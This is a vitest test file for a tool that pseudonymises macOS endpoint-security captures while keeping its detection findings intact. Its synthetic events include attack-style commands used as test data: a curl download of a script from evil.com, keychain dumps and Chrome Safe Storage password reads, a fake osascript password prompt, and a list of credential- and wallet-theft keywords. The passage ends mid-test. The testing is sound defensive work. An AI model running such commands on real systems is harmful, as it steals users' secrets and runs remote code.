import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import path from 'node:path';
import { describe, expect, test } from 'vitest';
import { buildModel } from '../src/model/builder';
import { RECON_TOOLS, SHELLS } from '../src/rules/rules';
import { esClone, esCreate, esExec, esLink, esProc } from './clean-fixture';
import { type CleanRun, events, JDOE_ENV, JQ, keyed, lines, parseKey, runClean, SCRIPT, SYNTHETIC, synthLines, tmpDir, userProc, zsh } from './clean-helpers';
import { findingSignature } from './helpers';

// The capture cleaner on arguments, free text, credentials, data and the environment.
describe.skipIf(!fs.existsSync(JQ))('the stream between jq and the files', () => {
  // A stand-in for jq that says what the real program says on stderr, so the plumbing is tested on its own.
  test('with a stand-in jq: K lines go to the key file, the S line to the stats file, anything else to stderr, and stdout is only the capture', () => {
    const dir = tmpDir();
    const fakeJq = path.join(dir, 'fake-jq');
    fs.writeFileSync(fakeJq, [
      '#!/bin/bash',
      'while IFS= read -r l; do',
      '  printf "K\\tname\\tname1\\t%s\\n" "\\"real $l\\"" >&2',
      '  echo "a diagnostic about $l" >&2',
      '  echo "{\\"cleaned\\":\\"$l\\"}"',
      'done',
      'printf \'S\\t{"eventsIn":2}\\n\' >&2',
    ].join('\n'), { mode: 0o755 });
    const key = path.join(dir, 'key');
    const stats = path.join(dir, 'stats');
    fs.writeFileSync(key, 'kind\tplaceholder\treal\n');
    const r = spawnSync('/bin/bash', ['-c', `FICUS_CLEAN_SOURCE_ONLY=1 . "${SCRIPT}"; run_cleaner "${dir}/cfg" "${key}" "${stats}"; echo "status $?" >&2`], {
      input: 'one\ntwo\n', env: { ...process.env, FICUS_CLEAN_JQ: fakeJq },
    });
    expect(r.stdout.toString()).toBe('{"cleaned":"one"}\n{"cleaned":"two"}\n');
    expect(fs.readFileSync(key, 'utf8')).toBe('kind\tplaceholder\treal\nname\tname1\t"real one"\nname\tname1\t"real two"\n');
    expect(fs.readFileSync(stats, 'utf8')).toBe('{"eventsIn":2}\n');
    const err = r.stderr.toString();
    expect(err).toContain('a diagnostic about one');
    expect(err).not.toMatch(/^K\t/m);
    expect(err).toContain('status 0');
  });

  // The real program, with only the cleaning swapped for a minting stand-in: the call in `step` is renamed, so the real
  // state, numbering, K lines and S line run under the real jq, whatever clean_event grows into.
  test('the real program writes a K line per placeholder, numbers on from a loaded key, and ends with the stats', () => {
    const dir = tmpDir();
    const program = fs.readFileSync(path.resolve(__dirname, '..', 'scripts', 'ficus-clean.jq'), 'utf8');
    expect(program).toContain('clean_event($seen)');
    const mint = [
      'def mint_event($state):',
      '  .who as $w',
      '  | if $state.map.user[$w] != null then {event: (.who = $state.map.user[$w]), state: $state, new: []}',
      '    else ($state.next.user // 1) as $n | "user\\($n)" as $p',
      '      | {event: (.who = $p), state: ($state | .map.user[$w] = $p | .next.user = $n + 1), new: [{kind: "user", placeholder: $p, real: $w}]}',
      '    end;',
    ].join('\n');
    const scratch = path.join(dir, 'mint.jq');
    fs.writeFileSync(scratch, mint + '\n' + program.replace('clean_event($seen)', 'mint_event($seen)'));
    const loadedKey = path.join(dir, 'loaded.key.tsv');
    fs.writeFileSync(loadedKey, 'kind\tplaceholder\treal\nuser\tuser4\t"known"\n');
    const key = path.join(dir, 'run.key.tsv');
    fs.writeFileSync(key, 'kind\tplaceholder\treal\n');
    const stats = path.join(dir, 'stats');
    const nasty = 'a\tb\n"c"\\d';
    const input = [nasty, 'known', nasty, 'fresh'].map(w => JSON.stringify({ who: w, global_seq_num: 1 })).join('\n') + '\n'
      + 'not json\n' + JSON.stringify({ who: 'late', global_seq_num: 4 }) + '\n';
    const r = spawnSync('/bin/bash', ['-c', [
      `FICUS_CLEAN_SOURCE_ONLY=1 . "${SCRIPT}"`,
      `CLEAN_PROGRAM="${scratch}"; DOMAINS=(); SEED_FILE=; LOADED_KEY="${loadedKey}"`,
      `write_config "${dir}/cfg.json" && run_cleaner "${dir}/cfg.json" "${key}" "${stats}"`,
    ].join('\n')], { input, env: process.env });
    expect(r.status, r.stderr.toString()).toBe(0);
    // `known` keeps its loaded placeholder; new values continue at user5, and a repeat reuses its placeholder.
    expect(lines(r.stdout.toString()).map(l => (JSON.parse(l) as { who: string }).who))
      .toEqual(['user5', 'user4', 'user5', 'user6', 'user7']);
    expect(parseKey(fs.readFileSync(key, 'utf8'))).toEqual([
      { kind: 'user', placeholder: 'user5', real: nasty },
      { kind: 'user', placeholder: 'user6', real: 'fresh' },
      { kind: 'user', placeholder: 'user7', real: 'late' },
    ]);
    // Each real value is one JSON string on one line, so tabs, newlines and quotes survive.
    expect(fs.readFileSync(key, 'utf8').split('\n')[1]).toBe(`user\tuser5\t${JSON.stringify(nasty)}`);
    expect(JSON.parse(fs.readFileSync(stats, 'utf8'))).toEqual({
      eventsIn: 6, eventsOut: 5, unreadable: 1, uncleaned: 0, seqGaps: 2, redacted: 0, placeholders: { user: 3 }, shortAccounts: [],
    });
    expect(r.stderr.toString()).not.toMatch(/^[KS]\t/m);
  });

  test('write_config turns -D, -S and a loaded key into the config the program reads', () => {
    const dir = tmpDir();
    const seeds = path.join(dir, 'seeds.tsv');
    const key = path.join(dir, 'in.key.tsv');
    fs.writeFileSync(seeds, 'user\talice\nhost\tbox.corp.example\n');
    fs.writeFileSync(key, 'kind\tplaceholder\treal\nname\tname7\t"a\\tb\\nc"\nrealname\tPerson 2\t"Alice A"\n');
    const cfg = path.join(dir, 'cfg.json');
    const r = spawnSync('/bin/bash', ['-c',
      `FICUS_CLEAN_SOURCE_ONLY=1 . "${SCRIPT}"; DOMAINS=(Corp.Example .other.example); SEED_FILE="${seeds}"; LOADED_KEY="${key}"; write_config "${cfg}"`]);
    expect(r.status, r.stderr.toString()).toBe(0);
    expect(JSON.parse(fs.readFileSync(cfg, 'utf8'))).toEqual({
      seeds: [{ kind: 'user', value: 'alice' }, { kind: 'host', value: 'box.corp.example' }],
      domains: ['corp.example', 'other.example'],
      key: [{ kind: 'name', placeholder: 'name7', real: 'a\tb\nc' }, { kind: 'realname', placeholder: 'Person 2', real: 'Alice A' }],
      keep: [],
    });
  });
});

// ---- arguments and text -----------------------------------------------------------------------------------------
describe.skipIf(!fs.existsSync(JQ))('arguments and text', () => {
  // Each program runs in its own process: a shell child (pid N) execs it (pid N, a new pidversion).
  const child = (pid: number): ReturnType<typeof esProc> => esProc({ pid, path: '/bin/zsh', platform: true, signingId: 'com.apple.zsh', ppid: 300 });
  const sysImage = (pid: number, p: string): ReturnType<typeof esProc> =>
    esProc({ pid, pidversion: pid + 2000, path: p, platform: true, signingId: `com.apple.${p.split('/').pop()!}`, ppid: 300 });
  const run = (pid: number, p: string, args: string[], cwd: string, seq: number, extra: { stdinPipe?: boolean } = {}): string =>
    esExec(child(pid), sysImage(pid, p), { args, cwd, env: JDOE_ENV, seq, ...extra });
  const sameFindings = (raw: string, out: string): void => {
    const sig = findingSignature(buildModel(lines(raw)));
    expect(findingSignature(buildModel(lines(out)))).toEqual(sig);
  };

  test('clean -i - reads standard input', () => {
    const r = runClean(['clean', '-i', '-', '-o', '-'], { input: fs.readFileSync(SYNTHETIC, 'utf8') });
    expect(r.status, r.stderr).toBe(0);
    expect(lines(r.out)).toHaveLength(synthLines().length);
    expect(r.summary['raw capture, left as it was']).toBe('(standard input)');
  });

  test('relative arguments under a cleaned cwd are cleaned', () => {
    const input = [
      run(500, '/usr/bin/zip', ['zip', '-r', 'board.zip', 'Q3 Financials', '--out=Minutes.pdf', './Offsite/Agenda.docx', '../Merger.key'],
        '/Users/jdoe/Documents', 1),
      esCreate(zsh, { path: '/Users/jdoe/Documents/Q3 Financials/x.xlsx' }, 2),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const names = keyed(r.key, 'name');
    const ev = events(r.out);
    const args = ev[0]!.event.exec.args as string[];
    expect(args).toHaveLength(7);
    expect(args.slice(0, 2)).toEqual(['zip', '-r']);
    expect(args[2]).toMatch(/^name\d+\.zip$/);
    expect(args[3]).toBe(names.get('Q3 Financials'));
    expect(args[4]).toMatch(/^--out=name\d+\.pdf$/);
    expect(args[5]).toMatch(/^\.\/name\d+\/name\d+\.docx$/);
    expect(args[6]).toMatch(/^\.\.\/name\d+\.key$/);
    // The same name in a full path gets the same placeholder.
    expect(ev[1]!.event.create.destination.existing_file.path).toBe(`/Users/user1/Documents/${names.get('Q3 Financials')}/${names.get('x.xlsx')}`);
    for (const s of ['board', 'Q3', 'Financials', 'Minutes', 'Offsite', 'Agenda', 'Merger']) expect(r.out, s).not.toContain(s);
  });

  test('a relative argv[0] has its folders cleaned and keeps its program name', () => {
    const tool = userProc(506, '/usr/local/bin/tool', { pidversion: 2506 });
    const input = [
      esExec(child(506), tool, { args: ['./Q3 Kit/tool', '-v'], cwd: '/Users/jdoe/Documents', env: JDOE_ENV, seq: 1 }),
      esExec(child(507), tool, { args: ['tool', 'x'], cwd: '/Users/jdoe/Documents', env: JDOE_ENV, seq: 2 }),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    expect(ev[0]!.event.exec.args).toEqual([`./${keyed(r.key, 'name').get('Q3 Kit')}/tool`, '-v']);
    expect(ev[1]!.event.exec.args).toEqual(['tool', 'x']);
    expect(r.out).not.toContain('Q3');
  });

  // An argument the keychain rule matches as a phrase stays for security, but is a name for any other program.
  test('rule phrases are kept for the program that the rule reads them from', () => {
    const input = [
      run(508, '/usr/bin/open', ['open', 'Exodus 14 notes.pdf'], '/Users/jdoe/Documents', 1),
      run(509, '/usr/bin/security', ['security', 'find-generic-password', '-s', 'Exodus 14 notes'], '/Users/jdoe/Documents', 2),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    expect(ev[0]!.event.exec.args).toEqual(['open', keyed(r.key, 'name').get('Exodus 14 notes.pdf')]);
    expect(ev[1]!.event.exec.args).toEqual(['security', 'find-generic-password', '-s', 'Exodus 14 notes']);
    sameFindings(input, r.out);
  });

  // Rules that resolve relative arguments against the cwd (archive staging, osascript from a file) see the same place.
  test('rules that read relative arguments against a strong cwd give the same findings', () => {
    const input = [
      run(580, '/usr/bin/zip', ['zip', '-r', 'out.zip', 'loot'], '/Users/jdoe/Downloads', 1),
      run(581, '/usr/bin/tar', ['tar', 'czf', 'x.tgz', '.hidden/data'], '/tmp/x', 2),
      run(582, '/usr/bin/osascript', ['osascript', 'collect.scpt'], '/Users/jdoe/Downloads', 3),
      run(583, '/usr/bin/osascript', ['osascript', 'collect.scpt'], '/tmp/x', 4),
      run(584, '/usr/bin/ditto', ['ditto', '-c', '-k', 'Board Files', 'board.zip'], '/Users/Shared', 5),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const sig = findingSignature(buildModel(lines(input)));
    expect(sig.size).toBeGreaterThan(3);
    expect(findingSignature(buildModel(lines(r.out)))).toEqual(sig);
    expect(r.out).not.toMatch(/collect|Board|board|hidden/);
  });

  test('under a cleaned cwd, URLs, launchctl targets, rule words and inline code stay', () => {
    const input = [
      run(501, '/usr/bin/curl', ['curl', '-H', 'Accept: text/html', '-o', 'x.py', 'https://example.com/a/b.py'], '/Users/jdoe/Desktop/Merger', 1),
      run(502, '/bin/launchctl', ['launchctl', 'bootstrap', 'gui/501', 'agent.plist'], '/Users/jdoe/Desktop/Merger', 2),
      run(503, '/usr/bin/security', ['security', 'find-generic-password', '-s', 'Chrome Safe Storage', '-w'], '/Users/jdoe/Desktop/Merger', 3),
      run(504, '/usr/bin/osascript', ['osascript', '-e', 'display dialog "Board pack.pdf is ready" with hidden answer'], '/Users/jdoe/Desktop/Merger', 4),
      run(505, '/usr/bin/python3', ['python3', '-c', 'print 1 2.py'], '/Users/jdoe/Desktop/Merger', 5),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const args = events(r.out).map(e => e.event.exec.args as string[]);
    // A header's value is data, wherever the cwd is; its name stays (it is no relative name).
    expect(args[0]!.slice(0, 4)).toEqual(['curl', '-H', `Accept: ${keyed(r.key, 'data').get('text/html')}`, '-o']);
    expect(args[0]![4]).toMatch(/^name\d+\.py$/);
    const n = keyed(r.key, 'name');
    expect(args[0]![5]).toBe(`https://example.com/${n.get('a')}/${n.get('b.py')}`);
    expect(args[1]!.slice(0, 3)).toEqual(['launchctl', 'bootstrap', 'gui/501']);
    expect(args[1]![3]).toMatch(/^name\d+\.plist$/);
    expect(args[2]).toEqual(['security', 'find-generic-password', '-s', 'Chrome Safe Storage', '-w']);
    expect(args[3]).toEqual(['osascript', '-e', 'display dialog "Board pack.pdf is ready" with hidden answer']);
    expect(args[4]).toEqual(['python3', '-c', 'print 1 2.py']);
    sameFindings(input, r.out);
  });

  test('relative arguments under a kept cwd keep unknown names, and replace mapped ones', () => {
    const input = [
      esCreate(zsh, { path: '/Users/jdoe/Documents/Q3-acquisition.pdf' }, 1),
      run(510, '/bin/ls', ['ls', 'Foo', 'Q3-acquisition.pdf'], '/usr/local', 2),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    expect(events(r.out)[1]!.event.exec.args).toEqual(['ls', 'Foo', keyed(r.key, 'name').get('Q3-acquisition.pdf')]);
  });

  test('a mapped name is replaced in free text', () => {
    const input = [
      esCreate(zsh, { path: '/Users/jdoe/Documents/Q3-acquisition.pdf' }, 1),
      esCreate(zsh, { path: '/Users/jdoe/Documents/Board Deck.key' }, 2),
      esCreate(zsh, { path: '/Users/jdoe/Desktop/Merger/Z5' }, 3),
      run(520, '/usr/bin/osascript', ['osascript', '-e', 'tell app "Finder" to open "Q3-acquisition.pdf"',
        '-e', 'tell app "Keynote" to open "Board Deck.key" -- see Merger. Z5'], '/', 4),
      run(521, '/bin/sh', ['sh', '-c', 'cp Q3-acquisition.pdf Merger/;echo Merger'], '/', 5),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const names = keyed(r.key, 'name');
    const ev = events(r.out);
    expect(ev[3]!.event.exec.args).toEqual(['osascript', '-e', `tell app "Finder" to open "${names.get('Q3-acquisition.pdf')}"`,
      // Names shorter than 4 characters are only replaced inside paths.
      '-e', `tell app "Keynote" to open "${names.get('Board Deck.key')}" -- see ${names.get('Merger')}. Z5`]);
    expect(ev[4]!.event.exec.args).toEqual(['sh', '-c', `cp ${names.get('Q3-acquisition.pdf')} ${names.get('Merger')}/;echo ${names.get('Merger')}`]);
    for (const s of ['Q3', 'Board', 'Merger']) expect(r.out, s).not.toContain(s);
  });

  test('a name seen before its program ran', () => {
    const dropper = userProc(530, '/Users/jdoe/Downloads/Zoom_Installer', { pidversion: 2530 });
    const input = [
      esCreate(zsh, { path: '/Users/jdoe/Downloads/Zoom_Installer' }, 1),
      esExec(child(530), dropper, { args: ['/Users/jdoe/Downloads/Zoom_Installer'], cwd: '/Users/jdoe/Downloads', env: JDOE_ENV, seq: 2 }),
    ].join('\n') + '\n';
    // clean -i FILE looks for the programs first, so the name is kept everywhere, also as a pretty-printed export.
    const pretty = lines(input).map(l => JSON.stringify(JSON.parse(l), null, 2)).join('\n') + '\n';
    for (const viaFile of [runClean(['clean', '-o', '-'], { input }), runClean(['clean', '-o', '-'], { input: pretty })]) {
      expect(viaFile.status, viaFile.stderr).toBe(0);
      expect(keyed(viaFile.key, 'name').has('Zoom_Installer')).toBe(false);
      expect(events(viaFile.out)[0]!.event.create.destination.existing_file.path).toBe('/Users/user1/Downloads/Zoom_Installer');
      sameFindings(input, viaFile.out);
    }
    // Known limitation of stdin mode: with no prescan the name has a placeholder until the program runs, so a finding
    // that joins a file write to the later run (dropped-then-executed) can be lost. Other findings stay (README: Cleaning).
    const viaStdin = runClean(['clean', '-i', '-', '-o', '-'], { input });
    expect(viaStdin.status, viaStdin.stderr).toBe(0);
    expect(keyed(viaStdin.key, 'name').has('Zoom_Installer')).toBe(true);
    // Here the create still carries the placeholder, so the join by path fails: pinned as the known loss.
    const expected = findingSignature(buildModel(lines(input)));
    expect(expected.get('530:1530')).toContain('dropped-then-executed:high:queued');
    expected.set('530:1530', expected.get('530:1530')!.filter(f => !f.startsWith('dropped-then-executed:')));
    expect(findingSignature(buildModel(lines(viaStdin.out)))).toEqual(expected);
  });

  test('folders named after rule words do not break rules', () => {
    const input = [
      ...['Chrome', 'dialog', 'load', 'Volumes', 'Safe Storage', 'answer'].map((w, i) => esCreate(zsh, { path: `/Users/jdoe/Documents/${w}/x${i}.txt` }, i + 1)),
      run(540, '/usr/bin/security', ['security', 'find-generic-password', '-s', 'Chrome Safe Storage', '-w'], '/Users/jdoe/Documents', 10),
      run(541, '/usr/bin/osascript', ['osascript', '-e', 'display dialog "Update needed" default answer "" with hidden answer'], '/Users/jdoe/Documents', 11),
      run(542, '/bin/launchctl', ['launchctl', 'load', '/Users/jdoe/Library/LaunchAgents/x.plist'], '/Users/jdoe/Documents', 12),
      run(543, '/bin/launchctl', ['launchctl', 'load', 'Volumes/x.plist'], '/Users/jdoe/Documents', 13),
      run(544, '/bin/sh', ['sh', '-c', 'echo Chrome Safe Storage; echo load dialog answer'], '/Users/jdoe/Documents', 14),
      // What the rules match as a phrase stays whole, even with other words in it, and even when a folder has that name.
      esCreate(zsh, { path: '/Users/jdoe/Documents/Ficus Lab Safe Storage/y.txt' }, 15),
      run(545, '/usr/bin/security', ['security', 'find-generic-password', '-s', 'Ficus Lab Safe Storage', '-w'], '/Users/jdoe/Documents', 16),
      run(546, '/usr/bin/security', ['security', 'find-generic-password', '-s', 'Exodus Backup', '-a', 'Brave Browser'], '/Users/jdoe/Documents', 17),
      run(547, '/bin/sh', ['sh', '-c', 'security find-generic-password -s "Ficus Lab Safe Storage"'], '/', 18),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const args = events(r.out).filter(e => e.event.exec).map(e => e.event.exec.args as string[]);
    expect(args[0]).toEqual(['security', 'find-generic-password', '-s', 'Chrome Safe Storage', '-w']);
    expect(args[1]).toEqual(['osascript', '-e', 'display dialog "Update needed" default answer "" with hidden answer']);
    expect(args[2]).toEqual(['launchctl', 'load', '/Users/user1/Library/LaunchAgents/x.plist']);
    expect(args[3]!.slice(0, 2)).toEqual(['launchctl', 'load']);
    expect(args[3]![2]).toMatch(/^Volumes\/name\d+\.plist$/);
    expect(args[4]).toEqual(['sh', '-c', 'echo Chrome Safe Storage; echo load dialog answer']);
    expect(args[5]).toEqual(['security', 'find-generic-password', '-s', 'Ficus Lab Safe Storage', '-w']);
    expect(args[6]).toEqual(['security', 'find-generic-password', '-s', 'Exodus Backup', '-a', 'Brave Browser']);
    // In shell text, which the rules do not read, the folder's name is a mapped name like any other.
    expect(args[7]).toEqual(['sh', '-c', `security find-generic-password -s "${keyed(r.key, 'name').get('Ficus Lab Safe Storage')}"`]);
    sameFindings(input, r.out);
  });

  // The words come partly from src/rules/rules.ts itself, so a new recon tool or shell there fails this test until
  // PROTECTED in scripts/ficus-clean.jq has it.
  test('words the rules look for stay outside paths, even when a folder has that name', () => {
    const sample = [
      'load', 'bootstrap', 'submit', 'disable', 'enable', 'display', 'dialog', 'hidden', 'answer', 'authonly', '-authonly',
      'Safe', 'Storage', 'Chrome', 'Chromium', 'Brave', 'Vivaldi', 'Opera', 'quarantine', 'com.apple.quarantine',
      'Exodus', 'Electrum', 'MetaMask', 'Ledger', 'Atomic', 'Wallet', 'Coinomi', 'find-generic-password', 'find-internet-password',
      'dump-keychain', 'unlock-keychain', 'export', 'add-trusted-cert', 'authorizationdb', 'write', 'deny', 'unspecified',
      'authenticated-root', 'clear', 'remove', 'empty', 'javascript', 'dgst', 'sha256', 'ripemd160', 'curl', 'wget', 'osascript',
      'python3', 'perl5.30', 'ruby', 'node', 'launchctl', 'xattr', 'base64', 'openssl', 'ditto', 'zip', 'tar', 'dscl', 'security',
      'spctl', 'csrutil', 'networksetup', 'xpcproxy',
      ...RECON_TOOLS.keys(), ...[...SHELLS].map(s => s.split('/').pop()!),
    ];
    const folders = sample.filter(w => !w.startsWith('-'));
    const input = [
      ...folders.map((w, i) => esCreate(zsh, { path: `/Users/jdoe/Documents/${w}/f.txt` }, i + 1)),
      esExec(child(550), userProc(550, '/usr/local/bin/tool', { pidversion: 2550 }), { args: ['tool', ...sample], cwd: '/Users/jdoe/Documents', env: JDOE_ENV, seq: 500 }),
      run(551, '/bin/sh', ['sh', '-c', sample.join(' ')], '/', 501),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    expect(ev[folders.length]!.event.exec.args).toEqual(['tool', ...sample]);
    expect(ev[folders.length + 1]!.event.exec.args).toEqual(['sh', '-c', sample.join(' ')]);
  });

  test('the every-rule story run from a home folder', () => {
    const lab = spawnSync('/bin/bash', [path.resolve(__dirname, '..', 'scripts', 'ficus-lab.sh'), 'synthetic', '--stdout']).stdout.toString('utf8');
    const moved = lines(lab).map(l => {
      const e = JSON.parse(l) as { event?: { exec?: { cwd?: { path: string } } } };
      if (e.event?.exec?.cwd) e.event.exec.cwd.path = '/Users/learner/Documents/Board';
      return JSON.stringify(e);
    }).join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input: moved });
    expect(r.status, r.stderr).toBe(0);
    expect(r.out).not.toContain('Board');
    const sig = findingSignature(buildModel(lines(moved)));
    expect(sig.size).toBeGreaterThan(5);
    expect(findingSignature(buildModel(lines(r.out)))).toEqual(sig);
  });

  test('two runs sharing a key give the same placeholders', () => {
    const key = path.join(tmpDir(), 'shared.key.tsv');
    const a = [
      esCreate(zsh, { path: '/Users/jdoe/Documents/Q3-acquisition.pdf' }, 1),
      esCreate(zsh, { path: '/Users/jdoe/Desktop/Merger/x.txt' }, 2),
    ].join('\n') + '\n';
    const b = [
      esCreate(zsh, { path: '/Users/jdoe/Downloads/Payroll.xlsx' }, 1),
      esCreate(zsh, { path: '/Users/jdoe/Downloads/Q3-acquisition.pdf' }, 2),
      run(560, '/usr/bin/osascript', ['osascript', '-e', 'open "Q3-acquisition.pdf"'], '/', 3),
    ].join('\n') + '\n';
    const ra = runClean(['clean', '-o', '-', '-k', key], { input: a });
    expect(ra.status, ra.stderr).toBe(0);
    const afterA = keyed(ra.key, 'name');
    const rb = runClean(['clean', '-o', '-', '-k', key], { input: b });
    expect(rb.status, rb.stderr).toBe(0);
    const q3 = afterA.get('Q3-acquisition.pdf')!;
    const ev = events(rb.out);
    expect(ev[0]!.event.create.destination.existing_file.path).toMatch(/^\/Users\/user1\/Downloads\/name\d+\.xlsx$/);
    expect(ev[1]!.event.create.destination.existing_file.path).toBe(`/Users/user1/Downloads/${q3}`);
    expect(ev[2]!.event.exec.args).toEqual(['osascript', '-e', `open "${q3}"`]);
    const num = (ph: string): number => Number(/\d+/.exec(ph)![0]);
    const payroll = keyed(rb.key, 'name').get('Payroll.xlsx')!;
    expect(num(payroll)).toBe(Math.max(...[...afterA.values()].map(num)) + 1);
    expect(keyed(rb.key, 'user')).toEqual(new Map([['jdoe', 'user1']]));
  });

  test('free text: quoted names with spaces, escaped spaces, $HOME, and chained paths', () => {
    const texts = [
      'echo "see /Users/jdoe/Secret Folder/x.pdf"',
      "echo 'see /Users/jdoe/Secret Folder/x.pdf' && ls",
      'ls /Users/jdoe/Secret\\ Folder/x.pdf | wc',
      'cat $HOME/Payroll/q.txt ${HOME}/Payroll/r.txt',
      '/Users/jdoe/Z5;/usr/bin/curl',
      '/usr/bin/x;/Volumes/Jdoe Passport/Z13',
      'osascript -e "do shell script \\"cp /Users/jdoe/Secret Folder/x.pdf /tmp/out\\""',
      'du -sh /Volumes/Jdoe Passport; echo done',
    ];
    const input = run(570, '/bin/sh', ['sh', ...texts], '/', 1) + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const n = keyed(r.key, 'name');
    const vol = keyed(r.key, 'volume').get('Jdoe Passport');
    expect(vol).toBe('vol1');
    const sf = `/Users/user1/${n.get('Secret Folder')}/${n.get('x.pdf')}`;
    expect(events(r.out)[0]!.event.exec.args).toEqual(['sh',
      `echo "see ${sf}"`,
      `echo 'see ${sf}' && ls`,
      `ls ${sf} | wc`,
      `cat $HOME/${n.get('Payroll')}/${n.get('q.txt')} \${HOME}/${n.get('Payroll')}/${n.get('r.txt')}`,
      `/Users/user1/${n.get('Z5')};/usr/bin/curl`,
      `/usr/bin/x;/Volumes/vol1/${n.get('Z13')}`,
      `osascript -e "do shell script \\"cp ${sf} /tmp/${n.get('out')}\\""`,
      'du -sh /Volumes/vol1; echo done',
    ]);
    for (const s of ['jdoe', 'Secret', 'Folder', 'Payroll', 'Passport', 'Z13', 'Z5']) expect(r.out, s).not.toContain(s);
  });

  test('keychain arguments of security are still cleaned of paths and mapped names, and keep what the rule reads', () => {
    const input = [
      esCreate(zsh, { path: '/Users/jdoe/Documents/x.txt' }, 1),
      run(590, '/usr/bin/security', ['security', 'unlock-keychain', '/Users/jdoe/Library/Keychains/Exodus Wallet.keychain-db'], '/', 2),
      run(591, '/usr/bin/security', ['security', 'dump-keychain', '/Users/jdoe/Documents/Board/coinomi.keychain-db'], '/', 3),
      run(592, '/usr/bin/security', ['security', 'find-generic-password', '-l', 'jdoe Exodus backup'], '/Users/jdoe/Documents', 4),
      run(593, '/usr/bin/security', ['security', 'find-generic-password', '-s', 'jdoe Safe Storage', '-w'], '/Users/jdoe/Documents', 5),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const args = events(r.out).filter(e => e.event.exec).map(e => e.event.exec.args as string[]);
    expect(args[0]![2]).toMatch(/^\/Users\/user1\/Library\/Keychains\/name\d+\.keychain-db$|^\/Users\/user1\/Library\/Keychains\/name\d+$/);
    expect(args[1]![2]).toMatch(/^\/Users\/user1\/Documents\/name\d+\/name\d+/);
    expect(args[2]).toEqual(['security', 'find-generic-password', '-l', 'user1 Exodus backup']);
    expect(args[3]).toEqual(['security', 'find-generic-password', '-s', 'user1 Safe Storage', '-w']);
    expect(r.out).not.toMatch(/jdoe|Exodus Wallet|Board|coinomi/);
    sameFindings(input, r.out);
  });

  test('mapped names written with escaped spaces in shell text are replaced', () => {
    const input = [
      esCreate(zsh, { path: '/Users/jdoe/Documents/Secret Plan.pdf' }, 1),
      esCreate(zsh, { path: '/Users/jdoe/Documents/Merger Deck.key' }, 2),
      run(594, '/bin/sh', ['sh', '-c', 'open Secret\\ Plan.pdf; cp Merger\\ Deck.key /tmp/'], '/', 3),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const n = keyed(r.key, 'name');
    expect(events(r.out)[2]!.event.exec.args).toEqual(['sh', '-c', `open ${n.get('Secret Plan.pdf')}; cp ${n.get('Merger Deck.key')} /tmp/`]);
  });

  test('shell words after a path stay apart: only a volume name runs on over a space', () => {
    const texts = [
      'curl -o /tmp/p evil.com/a.sh',
      'launchctl bootstrap /Users/jdoe/x gui/501/foo',
      'cp /Users/jdoe/a.tgz out/x.tgz',
      'tar czf /tmp/o.tgz Docs/x',
      'launchctl load /Users/jdoe/x.plist load/y',
      'ls /Volumes/Jdoe Passport/Z13',
    ];
    const input = run(595, '/bin/sh', ['sh', ...texts], '/', 1) + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const n = keyed(r.key, 'name');
    const args = events(r.out)[0]!.event.exec.args as string[];
    expect(args[1]).toBe(`curl -o /tmp/${n.get('p')} evil.com/a.sh`);
    expect(args[2]).toBe(`launchctl bootstrap /Users/user1/${n.get('x')} gui/501/foo`);
    expect(args[3]).toMatch(/^cp \/Users\/user1\/name\d+\.tgz name\d+\/name\d+\.tgz$/);
    expect(args[4]).toMatch(/^tar czf \/tmp\/name\d+\.tgz name\d+\/name\d+$/);
    expect(args[5]).toMatch(/^launchctl load \/Users\/user1\/name\d+\.plist name\d+\/name\d+$/);
    expect(args[6]).toBe(`ls /Volumes/vol1/${n.get('Z13')}`);
    expect(keyed(r.key, 'volume').get('Jdoe Passport')).toBe('vol1');
    for (const real of n.keys()) expect(real).not.toMatch(/ /);
    expect(r.out).not.toMatch(/jdoe|Docs|out\/|Passport/);
  });

  test('wget arguments keep whether they look like a URL to the rules', () => {
    const input = [
      run(596, '/usr/local/bin/wget', ['wget', 'Q3 Report/x'], '/Users/jdoe/Documents', 1),
      run(597, '/usr/local/bin/wget', ['wget', 'Merger_x/y'], '/Users/jdoe/Documents', 2),
      run(598, '/usr/local/bin/wget', ['wget', 'localhost:8080/x'], '/Users/jdoe/Documents', 3),
      run(599, '/usr/local/bin/wget', ['wget', 'intranet:8080/a.sh'], '/Users/jdoe/Documents', 4),
      run(600, '/usr/local/bin/wget', ['wget', 'intranet/a.sh'], '/Users/jdoe/Documents', 5),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const args = events(r.out).map(e => e.event.exec.args as string[]);
    // A URL's path is cleaned like names in a cleaned place, and a single-label host is an internal host; localhost
    // names no machine and stays. Each still looks like a URL to the download rule.
    const n = keyed(r.key, 'name');
    const h = keyed(r.key, 'host');
    expect(args[2]).toEqual(['wget', `localhost:8080/${n.get('x')}`]);
    expect(args[3]).toEqual(['wget', `${h.get('intranet')}:8080/${n.get('a.sh')}`]);
